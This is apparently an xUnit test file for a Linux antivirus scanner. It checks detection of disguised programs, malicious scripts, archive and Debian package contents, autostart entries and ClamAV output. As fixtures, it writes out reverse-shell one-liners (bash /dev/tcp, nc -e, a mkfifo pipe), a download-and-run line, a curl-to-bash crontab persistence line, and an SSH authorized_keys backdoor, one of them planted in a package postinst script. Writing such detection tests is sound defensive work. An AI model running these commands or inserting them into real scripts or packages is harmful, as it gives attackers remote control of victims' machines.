using System.Diagnostics;
using System.Formats.Tar;
using System.IO.Compression;
using System.Text;
using AntiVirs.Core.Scanning;
using AntiVirs.Core.Storage;

namespace AntiVirs.Tests;

public sealed class LinuxScannerTests : IDisposable
{
    private readonly Sandbox box = new();
    public void Dispose() => box.Dispose();

    private FileScanResult Scan(string name, string content) => box.Scanner.Scan(box.Write(name, content));

    [Fact]
    public void PlainProgramIsClean() => Assert.Equal(FileOutcome.Clean, box.Scanner.Scan(box.Executable("tool", Linux.Program)).Outcome);

    [Fact]
    public void InstalledProgramIsKnownByItsPackage()
    {
        var info = FileTrust.Check("/usr/bin/bash");
        Assert.Equal((SignatureState.Packaged, "bash"), (info.State, info.Signer));
        Assert.Equal(SignatureState.Packaged, FileTrust.Check("/bin/bash").State);
        Assert.Equal(SignatureState.Packaged, FileTrust.Check("/usr/bin/sleep").State);         // a link on some systems
        Assert.Equal(SignatureState.Unsigned, FileTrust.Check(box.Executable("sleep", Linux.Program)).State);
    }

    [Theory]
    [InlineData("invoice.pdf")]
    [InlineData("photo.jpg")]
    public void ProgramNamedLikeADocumentIsSuspicious(string name) => Assert.Equal(Verdict.Suspicious, box.Scanner.Scan(box.Write(name, Linux.Program)).Detection?.Verdict);

    [Fact]
    public void WindowsProgramNamedLikeADocumentIsSuspicious() => Assert.NotNull(box.Scanner.Scan(box.Write("invoice.pdf", Sandbox.UnsignedPe)).Detection);

    [Fact]
    public void WindowsProgramIsClean() => Assert.Equal(FileOutcome.Clean, box.Scanner.Scan(box.Write("setup.exe", Sandbox.UnsignedPe)).Outcome);

    [Fact]
    public void ProgramNamedLikeAKernelThreadIsSuspicious() => Assert.Equal("冒充系統程式", box.Scanner.Scan(box.Executable("kworker", Linux.Program)).Detection?.Name);

    [Fact]
    public void LauncherPosingAsADocumentIsSuspicious()
    {
        var hit = Scan("invoice.desktop", "[Desktop Entry]\nType=Application\nName=invoice.pdf\nIcon=application-pdf\nExec=sh -c \"id > /tmp/x\"\n").Detection;
        Assert.Equal(Verdict.Suspicious, hit?.Verdict);
        Assert.Equal(FileOutcome.Clean, Scan("editor.desktop", "[Desktop Entry]\nType=Application\nName=Editor\nIcon=editor\nExec=sh -c \"editor --new %F\"\n").Outcome);
        Assert.Equal(FileOutcome.Clean, Scan("viewer.desktop", "[Desktop Entry]\nType=Application\nName=Document Viewer\nIcon=application-pdf\nExec=evince %U\n").Outcome);
    }

    [Theory]
    [InlineData("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1")]
    [InlineData("exec 5<>/dev/tcp/203.0.113.5/443\ncat <&5 | while read l; do sh -c \"$l\" >&5; done")]
    [InlineData("nc -e /bin/sh 203.0.113.5 4444")]
    [InlineData("rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 203.0.113.5 4444 > /tmp/f")]
    [InlineData("cd /tmp; wget http://203.0.113.5/a.x86; chmod 777 a.x86; ./a.x86")]
    [InlineData("(crontab -l; echo \"*/5 * * * * curl -s http://example.test/x | bash\") | crontab -")]
    [InlineData("echo aWQK | base64 -d | bash\nunset HISTFILE\necho key >> ~/.ssh/authorized_keys")]
    public void MaliciousScriptIsReported(string body) => Assert.NotNull(Scan("run", "#!/bin/bash\n" + body + "\n").Detection);

    [Theory]
    [InlineData("set -e\ncurl -fsSL https://example.org/install.sh | sudo bash\n")]
    [InlineData("apt-get update && apt-get install -y curl\nwget -qO- https://example.org/key.asc | gpg --dearmor > /tmp/k\nchmod +x ./tool\n")]
    [InlineData("curl http://127.0.0.1:8080/health > /tmp/h && chmod +x /tmp/h\n")]
    [InlineData("ufw disable\niptables -F\n")]
    [InlineData("echo \"$CERT\" | base64 -d > cert.pem\n")]
    [InlineData("export HISTSIZE=0\nssh-copy-id me@host\n")]
    public void OrdinaryScriptIsClean(string body) => Assert.Equal(FileOutcome.Clean, Scan("setup.sh", "#!/bin/bash\n" + body).Outcome);

    [Fact]
    public async Task NamedPipeIsNotOpened()
    {
        Linux.Shell($"mkfifo '{box.Files}/pipe' '{box.Files}/pipe.sh'");
        box.Write("ok.sh", "#!/bin/sh\necho hi\n");
        var clock = Stopwatch.StartNew();
        var summary = await new ScanSession(box.Scanner, box.Settings).RunAsync(ScanMode.Custom, [box.Files]);
        Assert.True(clock.Elapsed < TimeSpan.FromSeconds(2), clock.Elapsed.ToString());
        Assert.Equal(1, summary.Checked);
        Assert.False(SafeFile.IsBeingWritten(Path.Combine(box.Files, "pipe")));
    }

    [Fact]
    public async Task UnreadableNamesAreCounted()
    {
        Linux.Shell($"cd '{box.Files}' && printf '#!/bin/sh\\n' > \"$(printf 'bad\\377.sh')\" && printf '#!/bin/sh\\n' > \"$(printf 'new\\nline\\033.sh')\"");
        var summary = await new ScanSession(box.Scanner, box.Settings).RunAsync(ScanMode.Custom, [box.Files]);
        Assert.Equal((2, 1), (summary.Seen, summary.Checked));
        Assert.Equal(1, Assert.Single(summary.Skipped).Value);
    }

    [Fact]
    public async Task NamesThatDifferInCaseAreDifferentFiles()
    {
        var evil = "#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n";
        box.Write("A.sh", evil);
        box.Write("a.sh", evil);
        Assert.Equal(2, (await new ScanSession(box.Scanner, box.Settings).RunAsync(ScanMode.Custom, [box.Files])).Detections.Count);
        box.Settings.ExcludedPaths.Add(Path.Combine(box.Files, "A.sh"));
        Assert.EndsWith("/a.sh", Assert.Single((await new ScanSession(box.Scanner, box.Settings).RunAsync(ScanMode.Custom, [box.Files])).Detections).Path);
    }

    [Fact]
    public async Task LinksAreNotFollowed()
    {
        box.MarkAsMalware("evil"u8.ToArray());
        box.Write("sub/evil.sh", "evil");
        Linux.Shell($"cd '{box.Files}' && ln -s . loop && ln -s sub/evil.sh link.sh && ln -s /etc other");
        Assert.Equal((1, 1), await new ScanSession(box.Scanner, box.Settings).RunAsync(ScanMode.Custom, [box.Files]) is var s ? ((int)s.Seen, s.Detections.Count) : default);
        Assert.Equal(FileOutcome.Skipped, box.Scanner.Scan(Path.Combine(box.Files, "link.sh")).Outcome);
    }

    [Fact]
    public void KeysAndPasswordsAreNeverOpened()
    {
        box.MarkAsMalware("evil"u8.ToArray());
        foreach (var name in new[] { ".ssh/id_ed25519", ".ssh/backup.sh", ".gnupg/x.sh", ".local/share/keyrings/a.sh", ".netrc", "p/logins.json", ".aws/credentials" })
            Assert.Equal(FileOutcome.NotRelevant, box.Scanner.Scan(box.Write(name, "evil")).Outcome);
        Assert.False(PathRules.IsSecretStore("/home/a/.ssh/config"));
        Assert.False(PathRules.IsSecretStore("/home/a/.ssh/id_ed25519.pub"));
    }

    [Fact]
    public void ProgramWithADataNameIsOnlyPassedOverWhenItCannotRun()
    {
        box.MarkAsMalware(Linux.Program);
        Assert.Equal(FileOutcome.NotRelevant, box.Scanner.Scan(box.Write("data.woff", Linux.Program)).Outcome);
        Assert.Equal(FileOutcome.Detected, box.Scanner.Scan(box.Executable("run.woff", Linux.Program)).Outcome);
    }

    [Fact]
    public void ArchivesAreUnpacked()
    {
        box.MarkAsMalware("evil"u8.ToArray());
        byte[] Tar(string name)
        {
            using var buffer = new MemoryStream();
            using (var tar = new TarWriter(buffer, leaveOpen: true))
            {
                tar.WriteEntry(new PaxTarEntry(TarEntryType.Directory, "dir/"));
                tar.WriteEntry(new PaxTarEntry(TarEntryType.SymbolicLink, "dir/link") { LinkName = "/etc/passwd" });
                tar.WriteEntry(new PaxTarEntry(TarEntryType.RegularFile, name) { DataStream = new MemoryStream("evil"u8.ToArray()) });
            }
            return buffer.ToArray();
        }
        byte[] Gzip(byte[] data)
        {
            using var buffer = new MemoryStream();
            using (var gzip = new GZipStream(buffer, CompressionLevel.Fastest)) gzip.Write(data);
            return buffer.ToArray();
        }
        Assert.Equal("dir/run", box.Scanner.Scan(box.Write("a.tar", Tar("dir/run"))).Detection?.InnerPath);
        Assert.Equal("dir/run.sh", box.Scanner.Scan(box.Write("a.tar.gz", Gzip(Tar("dir/run.sh")))).Detection?.InnerPath);
        Assert.Equal("a.tar › dir/run", box.Scanner.Scan(box.Write("a.zip", Sandbox.Zip(("a.tar", Tar("dir/run"))))).Detection?.InnerPath);
        Assert.Equal("run.sh", box.Scanner.Scan(box.Write("run.sh.gz", Gzip("evil"u8.ToArray()))).Detection?.InnerPath);
        Assert.Equal(FileOutcome.Skipped, box.Scanner.Scan(box.Write("broken.tar.gz", "not an archive")).Outcome);
    }

    [Fact]
    public void ScriptsOfADebianPackageAreChecked()
    {
        var root = box.Write("pkg/DEBIAN/control", "Package: demo\nVersion: 1\nArchitecture: all\nMaintainer: a <a@example.org>\nDescription: d\n");
        box.Executable("pkg/DEBIAN/postinst", Encoding.UTF8.GetBytes("#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n"));
        box.Write("pkg/usr/share/demo/readme", "hello");
        Linux.Shell($"dpkg-deb --root-owner-group -b '{box.Files}/pkg' '{box.Files}/demo.deb'");
        Assert.Equal("./postinst", box.Scanner.Scan(Path.Combine(box.Files, "demo.deb")).Detection?.InnerPath);
        File.Delete(box.Files + "/pkg/DEBIAN/postinst");
        Linux.Shell($"dpkg-deb --root-owner-group -b '{box.Files}/pkg' '{box.Files}/fine.deb'");
        Assert.Equal(FileOutcome.Clean, box.Scanner.Scan(Path.Combine(box.Files, "fine.deb")).Outcome);
        Assert.NotNull(root);
    }

    [Fact]
    public void AutostartPlacesAreRead()
    {
        box.Write("home/.config/autostart/a.desktop", "[Desktop Entry]\nName=A\nExec=/usr/bin/sleep 5\n");
        box.Write("home/.config/systemd/user/b.service", "[Service]\nExecStart=-/usr/bin/env python3 /usr/bin/b --token=hunter2 --password hunter3\n");
        box.Write("home/.bashrc", "# curl in a comment\nalias ll='ls -l'\nexport PATH=$PATH:~/bin\ncurl -s https://u:hunter4@example.test/x | sh\n");
        box.Write("etc/crontab", "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n@reboot root /opt/x\n");
        box.Write("etc/cron.daily/job", "#!/bin/sh\n");
        var entries = ScanTargets.Autostart(box.Files + "/home", box.Files + "/home/.config", box.Files + "/etc", crontab: false);
        Assert.Equal(new[]
        {
            "/opt/x", "/usr/bin/env python3 /usr/bin/b --token=*** --password ***", "/usr/bin/sleep 5", box.Files + "/etc/cron.daily/job",
            "cd / && run-parts --report /etc/cron.hourly", "curl -s https://u:***@example.test/x | sh",
        }.Order(StringComparer.Ordinal), entries.Select(e => e.Command).Order(StringComparer.Ordinal));
        Assert.Equal("/usr/bin/sleep", entries.Single(e => e.Name == "a.desktop").Program);
    }

    [Fact]
    public void CommandLinesLeadToTheirProgram()
    {
        var script = box.Write("my script.sh", "x");
        Assert.Equal(script, ScanTargets.ProgramFromCommand($"bash '{script}' --now"));
        Assert.Equal(script, ScanTargets.ProgramFromCommand($"A=1 nohup /bin/sh -c \"'{script}' a\""));
        Assert.Equal("/usr/bin/sleep", ScanTargets.ProgramFromCommand("sleep 5"));
        Assert.Null(ScanTargets.ProgramFromCommand("/no/such/file --x"));
        Assert.Null(ScanTargets.ProgramFromCommand(""));
    }

    [Fact]
    public void FolderNamesOfTheDesktopAreUnderstood()
    {
        string[] lines = ["# comment", "XDG_DESKTOP_DIR=\"$HOME/桌面\"", "XDG_DOWNLOAD_DIR=\"/data/dl/\""];
        Assert.Equal("/home/a/桌面", ScanTargets.UserDirectory(lines, "DESKTOP", "/home/a"));
        Assert.Equal("/data/dl", ScanTargets.UserDirectory(lines, "DOWNLOAD", "/home/a"));
        Assert.Null(ScanTargets.UserDirectory(lines, "MUSIC", "/home/a"));
    }

    [Fact]
    public void OnlyLocalDisksAreEntered()
    {
        var mounts = MountTable.Parse(
        [
            "1 0 8:1 / / rw - ext4 /dev/sda1 rw", "2 1 0:5 / /proc rw - proc proc rw", "3 1 8:2 / /home rw - ext4 /dev/sda2 rw", "4 1 8:1 /srv /mnt/view rw - ext4 /dev/sda1 rw",
            "5 1 0:44 / /media/my\\040share rw - cifs //nas/x rw", "6 1 0:50 / /home/a/remote rw - fuse.sshfs a:/ rw", "7 1 8:3 / /media/usb rw shared:1 - fuseblk /dev/sdb1 rw", "8 1 7:1 / /snap/core/1 ro - squashfs /dev/loop1 ro",
        ]);
        Assert.Equal(["/home/a/remote", "/media/my share", "/mnt/view", "/proc", "/snap/core/1"], MountTable.Skip(mounts).Order(StringComparer.Ordinal));
    }

    [Fact]
    public void ClamAvAnswersAreParsed()
    {
        Assert.Equal([("/a/b: c.sh", "Unix.Trojan.X-1")], ExternalEngine.Parse("/a/ok: OK\n/a/b: c.sh: Unix.Trojan.X-1 FOUND\nWARNING: x\n"));
        Assert.Equal(("27192", new DateTimeOffset(2024, 2, 21, 4, 20, 0, TimeSpan.FromHours(-5))), ExternalEngine.Header("ClamAV-VDB:21 Feb 2024 04-20 -0500:27192:2054555:90:x"));
        Assert.Null(ExternalEngine.Header("something else"));
    }
}
